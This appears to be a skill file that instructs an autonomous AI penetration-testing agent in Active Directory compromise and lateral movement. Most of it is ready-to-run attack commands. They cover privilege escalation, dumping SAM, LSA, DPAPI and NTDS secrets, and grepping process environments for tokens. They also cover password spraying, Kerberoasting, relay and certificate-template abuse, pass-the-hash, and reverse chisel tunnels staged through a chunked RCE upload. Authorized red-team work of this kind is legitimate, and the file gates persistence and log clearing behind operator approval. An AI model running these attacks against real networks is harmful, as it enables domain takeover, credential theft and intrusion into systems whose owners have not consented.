---
phase: "exploit→post"
name: ad-and-lateral
description: "Invoke this skill the moment any foothold exists (user-level counts) or an Active Directory/Kerberos/LDAP surface is reachable: the ACCESS -> EXHAUST -> PIVOT cycle, credential harvesting and spraying, adjacency enumeration without root, AD attack order from anonymous to domain admin, ticket and delegation abuse, and pivoting that survives a truncating channel."
---

# AD and Lateral Movement

This skill owns two things that are always the same job: what happens to a host the instant it is
touched, and how a Windows domain falls. It inherits `operator-protocol`; proof discipline, the
negatives ledger and the read-back rule are not restated here.

The single most expensive failure in this domain is not a missed exploit. It is a team that
compromised N hosts and called the rest decoys. Treat every foothold as a node in a graph that is
not yet drawn.

## 1. The exhaustion contract

Any access, at any privilege level, starts this cycle. Root is not a precondition.

1. **Privesc.** Run both ordered checklists in §3 against the current access. Record what worked
   and what failed with the command and its output — a silent failure is a defect.
2. **Credential harvest.** Read every channel in §4 that the access reaches. Write each credential
   to `record_fact` in the same step it is read, never batched for later.
3. **Host enumeration.** Users, groups, installed software, services, scheduled tasks, SSH keys,
   config files, shell history, environment, mounted shares, cloud metadata endpoints. The output
   of this step is what tells you whether step 2 was complete.
4. **Adjacency enumeration — mandatory even without root.**
   ```
   ip addr; ip route; arp -a; cat /etc/hosts; ss -tlnp
   ipconfig /all; route print; arp -a; type C:\Windows\System32\drivers\etc\hosts; netstat -ano
   ```
   Every address, subnet, route, DNS suffix and listening socket that is not the host you came
   from is a candidate edge. Write it with `insert_assets`, whether or not it answers yet.
5. **Segment recording.** For each newly reachable segment, record: the CIDR, the foothold that
   can reach it, the interface or route that proves reachability, and whether it was tested. A
   segment is recorded the moment it is visible, not after it is scanned.
6. **Probe the frontier.** From the foothold, reach one host in each new segment with a cheap
   connect probe. A timeout from a firewall is a result and goes in the coverage row; it is not
   permission to forget the segment.
7. **Stand up the pivot.** Convert the access into a persistent primitive (§5) even when privesc
   failed. A user shell plus a tunnel has unlocked more engagements than root on one box.

**Stop condition.** A host is exhausted only when all seven steps have a written outcome: privesc
attempted with both checklists, harvest run on every readable channel, host enum complete,
adjacency enumerated, every new segment recorded, the frontier probed once, and a pivot primitive
stood up or a recorded reason it could not be. Anything less is an open host, and an open host is
the one the next round re-walks.

**The failure mode has a name.** "We compromised N hosts and the rest look like decoys." Unreached
is not safe, not empty, and not a decoy. A credential or config that names a host proves the host
exists; route to it and let scope decide, never your impression of the hostname.

A multi-homed host is a pivot waypoint, not a terminus. The segment you arrived from is almost
never the only one the box touches.

## 2. Credential economics

A credential is lateral fuel, and fuel that sits unused is a lost marker.

- **The instant one exists, spend it.** Test it against every known service of the same class —
  SMB, WinRM, SSH, LDAP, MSSQL, MySQL, PostgreSQL, Redis, FTP, web admin, RDP, VNC — including
  hosts only reached (open port recorded) and never attacked. A DB you reached but never tried a
  working credential against is a wasted finding.
- **Spray the pattern, not just the literal string.** A harvested `Range<Service>@2026` style
  convention or an `app-name` default is a hypothesis about every sibling host. Derive the pattern
  and test it where the literal value cannot reach.
- **Harvest first, guess second.** Offline cracking of a captured hash is cheap and unbounded;
  online guessing is neither. Order: harvested plaintext → harvested hash (pass-the-hash where
  supported) → service defaults → the derived pattern → a handful of common — and stop there.
- **The online set is small and curated.** Service defaults, credentials already harvested, the
  engagement's derived pattern, a short common list. Never a multi-million-entry wordlist against
  a network login. Big lists are for offline cracking against a captured artefact.
- **Respect lockout before you spray.** Read the domain policy first (`netexec smb DC --pass-pol`
  or `crackmapexec` equivalent). One password across many users is lockout-safe; many passwords
  against one user is not. Pace to the policy and log every attempt in a coverage row with its
  `actor`.

## 3. Privilege escalation, ordered

Run in this order; each rung is cheap and the order front-loads the highest hit rate.

### Linux

1. `sudo -l` — read the allowed commands, then match each against GTFOBins. A permitted editor,
   pager, `find`, `tar`, `awk`, `env`, `python` is a root shell.
2. SUID and SGID: `find / -perm -4000 -type f 2>/dev/null` and `-2000`; GTFOBins each binary;
   compare against the distro's default set to spot the planted one.
3. Capabilities: `getcap -r / 2>/dev/null`. `cap_setuid`, `cap_setgid`, `cap_dac_read_search`,
   `cap_sys_admin` on a user binary is escalation.
4. Cron and timers: `cat /etc/crontab /etc/cron.*/*; systemctl list-timers --all`. Writable
   script, writable directory earlier in `PATH`, or a wildcard expansion is the vector.
5. Writable `/etc/passwd` or `/etc/shadow` — append a root user or a known hash and `su`.
6. `uname -r` → `searchsploit` kernel. Verify the kernel build before firing a PoC; a wrong
   exploit panics the host and burns the engagement.
7. `docker` group membership or a reachable `/var/run/docker.sock` — mount the host filesystem
   into a container and read `/etc/shadow`. `lxd` group and `lxc` follow the same pattern.
8. Localhost-only services from `ss -tlnp` — a database or admin panel bound to `127.0.0.1` is
   reachable from the shell without a firewall in the way.
9. Config files, backups and `.env`: `find / -name '*.bak' -o -name '*.old' -o -name '.env' 2>/dev/null`,
   DB connection strings, `.git/config` with embedded tokens.
10. Credentials in process environments: `for p in /proc/[0-9]*; do tr '\0' '\n' < $p/environ 2>/dev/null | grep -iE 'pass|token|key|secret'; done`.

### Windows

1. `whoami /all` — read `SeImpersonatePrivilege`, `SeAssignPrimaryTokenPrivilege`,
   `SeDebugPrivilege`, `SeBackupPrivilege`, `SeRestorePrivilege`, `SeTakeOwnershipPrivilege`
   before anything else. `SeImpersonate` is SYSTEM via PrintSpoofer (Seatbelt-era through Server
   2019), GodPotato (2022+ builds), or SigmaPotato where the others are patched.
2. Unquoted service paths: `wmic service get name,pathname,startmode | findstr /i /v "C:\Windows" | findstr /i /v '"'`.
   A writable directory in the unquoted path is a service-account shell.
3. Writable service binaries and `sc qc`/`sc config binPath` on services you can modify.
4. Registry autoruns and writable `Run` keys, plus writable scheduled tasks (`schtasks /query /fo LIST /v`).
5. `AlwaysInstallElevated` — `reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated`
   and the HKCU twin; both `1` means a crafted MSI runs as SYSTEM.
6. `SAM`/`SYSTEM` in `C:\Windows\Repair\` or `C:\Windows\System32\config\RegBack\` — offline hash
   extraction with `secretsdump -sam -system LOCAL`.
7. `cmdkey /list` — stored credentials, then `runas /savecred`.
8. PowerShell history: `type %APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt`;
   also `Unattend.xml`, `sysprep.inf`, `web.config`, `.config` files with connection strings.
9. WinPEAS or `winPEASx64.exe` as the sweep after the manual ladder, not instead of it.

## 4. Harvesting by channel

### Windows, with local admin (netexec order, each adds a different secret class)

```
netexec smb <host> -u <user> -p <pass> --sam        # local SAM: local account hashes
netexec smb <host> -u <user> -p <pass> --lsa        # LSA secrets: service passwords, cached domain creds, DPAPI keys
netexec smb <host> -u <user> -p <pass> --dpapi      # bare: ALL user secrets — browser, vault, cookies, Credential Manager
netexec smb <dc>   -u <user> -p <pass> --ntds       # DC only: every domain hash including krbtgt
```

- `--dpapi` stays **bare**. Adding `cookies`, `nosystem`, `wifi` or any subcommand *limits* the
  dump; the full dump is the point.
- Fallback when netexec's modules fail: `impacket-secretsdump <domain>/<user>:<pass>@<host>`, and
  `-hashes <lm:nt>` for pass-the-hash, and `-k -no-pass` with `KRB5CCNAME` set for a ticket.
- Windows-side fallbacks when remote tools are blocked: `reg save HKLM\SAM`, `reg save HKLM\SYSTEM`,
  `reg save HKLM\SECURITY`, then `secretsdump -sam -system -security LOCAL`; `mimikatz sekurlsa::logonpasswords`
  only where it is not blocked.

### Linux

- `/etc/shadow` when readable, plus `/etc/passwd` for the username map. Crack offline; do not
  re-guess online.
- `~/.bash_history` for every user with a home: commands carry passwords, tokens and internal
  hostnames. `~/.zsh_history`, `~/.mysql_history`, `~/.psql_history` are the same channel.
- `~/.ssh/` — private keys, `authorized_keys` (which tells you who else lands here), `known_hosts`
  (which tells you what this host reaches), `config` with `ProxyJump` chains.
- Config strings: application config, `.env`, `docker-compose.yml`, CI secrets, kube configs,
  database URLs with inline passwords.
- Browser stores: Firefox `logins.json` + `key4.db`, Chrome `Login Data` (encrypted, decrypt with
  the key from the same profile) — these are user secrets, and user secrets are often the
  cross-service credential that a host dump does not hold.
- Environment and process memory as in §3 step 10; tokens in `/proc/*/environ` and in CI runners.

## 5. Active Directory ladder

Work the four phases in order. Each phase is defined by its prerequisite, and the noise rises as
the prerequisite gets stronger, so the order is also the quiet order.

### Phase 1 — no credentials

- AS-REP roast: accounts with preauthentication disabled.
  `impacket-GetNPUsers <domain>/ -dc-ip <dc> -no-pass -usersfile users.txt -format hashcat` → `hashcat -m 18200`.
- Username enumeration: `kerbrute userenum --dc <dc> -d <domain> users.txt` (Kerberos pre-auth
  errors do not lock accounts), `enum4linux-ng -A <dc>`, `rpcclient -U '' -N <dc> -c 'enumdomusers'`.
- Anonymous LDAP bind: `ldapsearch -x -H ldap://<dc> -b "dc=<domain>,dc=<tld>" "(objectClass=user)" sAMAccountName`.
  Also read the password policy before any spray.
- NTLM relay, only when SMB signing is off: `netexec smb <subnet> --gen-relay-list relay.txt`,
  then `impacket-ntlmrelayx -tf relay.txt -smb2support`.

### Phase 2 — any domain user credential

- Kerberoast **before** AS-REP once you have a user: more targets, one request each.
  `impacket-GetUserSPNs <domain>/<user>:<pass> -dc-ip <dc> -request` → `hashcat -m 13100`.
- BloodHound as the map, not the trophy:
  `bloodhound-python -u <user> -p <pass> -d <domain> -ns <dc> -c All`, then read the shortest paths
  to Domain Admins and to any host where the user is local admin. `-c DCOnly` when collection is
  throttled.
- ADCS immediately: `certipy find -u <user>@<domain> -p <pass> -dc-ip <dc> -vulnerable`. A CA in
  the environment changes the whole ladder; see the ESC table below.
- `netexec smb <dc> -u <user> -p <pass> --gpp-passwords`, `netexec ldap <dc> -u <user> -p <pass> -M laps`.
- Read group membership for every group whose name implies control: `Account Operators`,
  `Backup Operators`, `Server Operators`, `DNSAdmins`, `Exchange Trusted Subsystem`.

### Phase 3 — hash or ticket in hand

- Pass-the-hash: `netexec smb <host> -u <user> -H <ntlm>`, `impacket-psexec -hashes :<ntlm> <domain>/<user>@<host>`
  (psexec, wmiexec, smbexec, atexec — pick by what the host allows; psexec writes a service and is
  the loudest).
- Pass-the-ticket: export `KRB5CCNAME`, then `impacket-secretsdump -k -no-pass <domain>/<user>@<host>`.
- Silver ticket for a specific service SPN; golden ticket only after `krbtgt` is in hand.
- RBCD when you can write `msDS-AllowedToActOnBehalfOfOtherIdentity` on a computer object:
  `impacket-rbcd -delegate-from <owned-machine>$ -delegate-to <target>$ -action write`, then
  `impacket-getST -spn cifs/<target> -impersonate Administrator`.
- Shadow credentials when you have `GenericWrite` on a computer or user:
  `pywhisker -d <domain> -u <user> -p <pass> --target <target>$ --action add`, then authenticate
  with the resulting PFX via PKINIT.
- ACL abuse with `bloodyAD` for `GenericAll`, `WriteDACL`, `WriteOwner`, `ForceChangePassword`.

### Phase 4 — delegation and certificates

- Discover delegation: `impacket-findDelegation <domain>/<user>:<pass> -dc-ip <dc>`.
- Unconstrained delegation host: coerce a DC to authenticate to it (PetitPotam, PrinterBug), capture
  the DC's TGT, then DCSync with it.
- Constrained delegation: `impacket-getST -spn <service>/<target> -impersonate Administrator <domain>/<svc>:<pass>`.
- ADCS: `certipy find -vulnerable`, then request per the ESC found.

| ESC | Misconfiguration | Result |
|---|---|---|
| ESC1 | template allows SAN + client auth, low-priv enrolment | request a cert as any user, including DA |
| ESC2 | template grants Any Purpose / no EKU | cert usable for any auth |
| ESC3 | Certificate Request Agent template | enrol on behalf of another user |
| ESC4 | writable template ACL | rewrite the template into ESC1 |
| ESC5 | writable PKI object (CA, templates container) | take over the CA |
| ESC6 | `EDITF_ATTRIBUTESUBJECTALTNAME2` on the CA | SAN override on any template |
| ESC7 | `ManageCA` / `ManageCertificates` on the CA | approve your own request, or set ESC6 |
| ESC8 | HTTP enrolment endpoint | NTLM relay to the CA web endpoint for a DC cert |

`certipy req -u <user>@<domain> -p <pass> -ca <CA> -template <tpl> -upn administrator@<domain>`,
then `certipy auth -pfx administrator.pfx -dc-ip <dc>` to get a TGT. Relay variant:
`certipy relay -target http://<ca>/certsrv/certfnsh.asp -template DomainController`.

### Prioritisation

Prefer the domain-admin path over local admin on one more box. A local admin is a host; DA is every
host. When both are open, take the one whose graph edge points at the domain, and record the other
as a frontier row. DCSync (`secretsdump <domain>/<user>:<pass>@<dc>`) is the endgame only when the
replication rights are proven, not assumed.

## 6. Pivoting

- **Choose the primitive by what you hold.** SSH credentials → `ssh -D 1080 <user>@<pivot> -N -f`
  (or `sshuttle -r <user>@<pivot> <cidr>` for transparent routing). No SSH but outbound egress →
  chisel: `chisel server --reverse --socks5` on your side, `chisel client <you>:<port> R:1080:socks`
  on the foothold. Need routes, not SOCKS, or a second hop → ligolo-ng with its TUN interface.
- **Never push a binary through a truncating channel unstaged.** A stateless RCE that cuts output
  will corrupt the upload and cost the session. Chunk it:
  ```
  split -b 2000 <(base64 -w0 chisel) /tmp/ch_
  for f in /tmp/ch_*; do <RCE> "echo -n $(cat "$f") >> /tmp/chisel.b64"; done
  <RCE> "base64 -d /tmp/chisel.b64 > /tmp/chisel && chmod +x /tmp/chisel && /tmp/chisel --version"
  ```
  Verify with `--version` before starting the client. A binary that did not print its version is
  not staged.
- **Read the tunnel back before trusting it.** Stand it up, then send one connect probe through it
  (`proxychains4 -q -f pc.conf nmap -sT -Pn -p 22,80,445 <internal-host>`). A hit is a live tunnel;
  silence is a dead one and must be recorded as such, not as "the segment is empty".
- **Nmap over SOCKS is `-sT -Pn`.** SYN and ping need raw sockets the proxy cannot carry; a
  filtered result from `-sS` over SOCKS is a false negative.
- **Serialise everything through one foothold.** One tunnel, one shell, one queue. Concurrent
  workers hammering a single RCE have destroyed a team's only access. Convert the bootstrap to a
  persistent primitive first, then run volume.
- **Record the tunnel as a live asset** with its local port and the foothold it rides, so the next
  worker routes through it instead of re-opening the RCE.

## 7. Operator approval required

These are the actions that can end an engagement, damage a real host, or make the work
undefendable. Document the mechanism, then ask before executing:

- **Persistence.** Services, scheduled tasks, SSH `authorized_keys`, cron, registry `Run`, account
  creation. The mechanism goes in the record; deployment waits for the operator.
- **Log clearing and timestomping.** `wevtutil cl`, `Clear-EventLog`, touching file times. This
  destroys the record a report depends on.
- **AMSI / ETW bypass.** Patching `AmsiScanBuffer` or `EtwEventWrite` on a production host is an
  action with a blast radius; it is not a recon step.
- **Destructive privesc primitives.** Kernel exploits, driver loads, and the
  `ld.so.preload` glibc failure: writing a preload entry on a host with a mismatched glibc leaves
  every binary unable to start, and the shell you rode in on dies with the host. Dirty Pipe,
  Dirty COW and OverlayFS variants all carry a panic risk on the wrong kernel.
- **Account lockout risk.** A spray that can lock a service account is a question, not a default.
  Read the policy first; when it is tight, one attempt per account.
- **Any write to a real customer's object.** Write-reachability is proven with your own record,
  your own account, or an id that cannot exist — never by mutating a stranger's row.

## 8. Recording every step

Each step of the cycle produces one coverage row and, where a value was obtained, one fact. The
row must let the next agent decide without re-running you.

- **Coverage row:** host, `actor` (the identity the step ran as), access level at the time,
  technique (`skill:ad-and-lateral` plus the named technique), the exact command, the verdict
  (`proven` / `ruled_out` / `blocked`), and the evidence artefact (file path, dump name, or the
  verbatim line that shows the result). A `blocked` row names the blocker — missing tool, missing
  identity, firewall — not "did not work".
- **Credential fact:** username, secret class (plaintext / NT hash / TGT / TGS / cert), the host
  and channel it came from, and where it has been tested. `record_fact` in the step you read it;
  a credential in a transcript and not in the graph does not exist.
- **Asset fact:** every newly reachable host, segment and service, with the foothold and interface
  that proves reachability.
- **Privilege fact:** the level reached, the exact command that proved it, and the read-back
  (`id`, `whoami /priv`, or the file you read) — never the exploit's banner.
- **A failed privesc is a row, not a silence.** Write the checklist items tried and their output;
  the absence of `SeImpersonate` on host A is what tells the next agent to spend on host B.

## Completion self-check

- [ ] Every host with any access completed the seven-step cycle, and each step has a written outcome.
- [ ] Adjacency was enumerated on every foothold, including the ones where privesc failed.
- [ ] Every new host and segment is an asset row with the foothold and interface that proves it.
- [ ] Every harvested credential is in the graph and has been tested against every known same-class
      service, including hosts only reached and never attacked.
- [ ] The AD ladder stopped at a named prerequisite — not at "no more ideas" — and the next rung is
      written with the exact command that would take it.
- [ ] Every pivot has a persistent primitive, a read-back probe that succeeded, and a recorded
      route; no volume rode a stateless RCE.
- [ ] No persistence, log clearing, AMSI/ETW patch or destructive primitive ran without operator
      approval, and every one of those that was documented is recorded as unexecuted.
- [ ] A skeptical reviewer reading only the graph could reproduce the chain and name the next step.
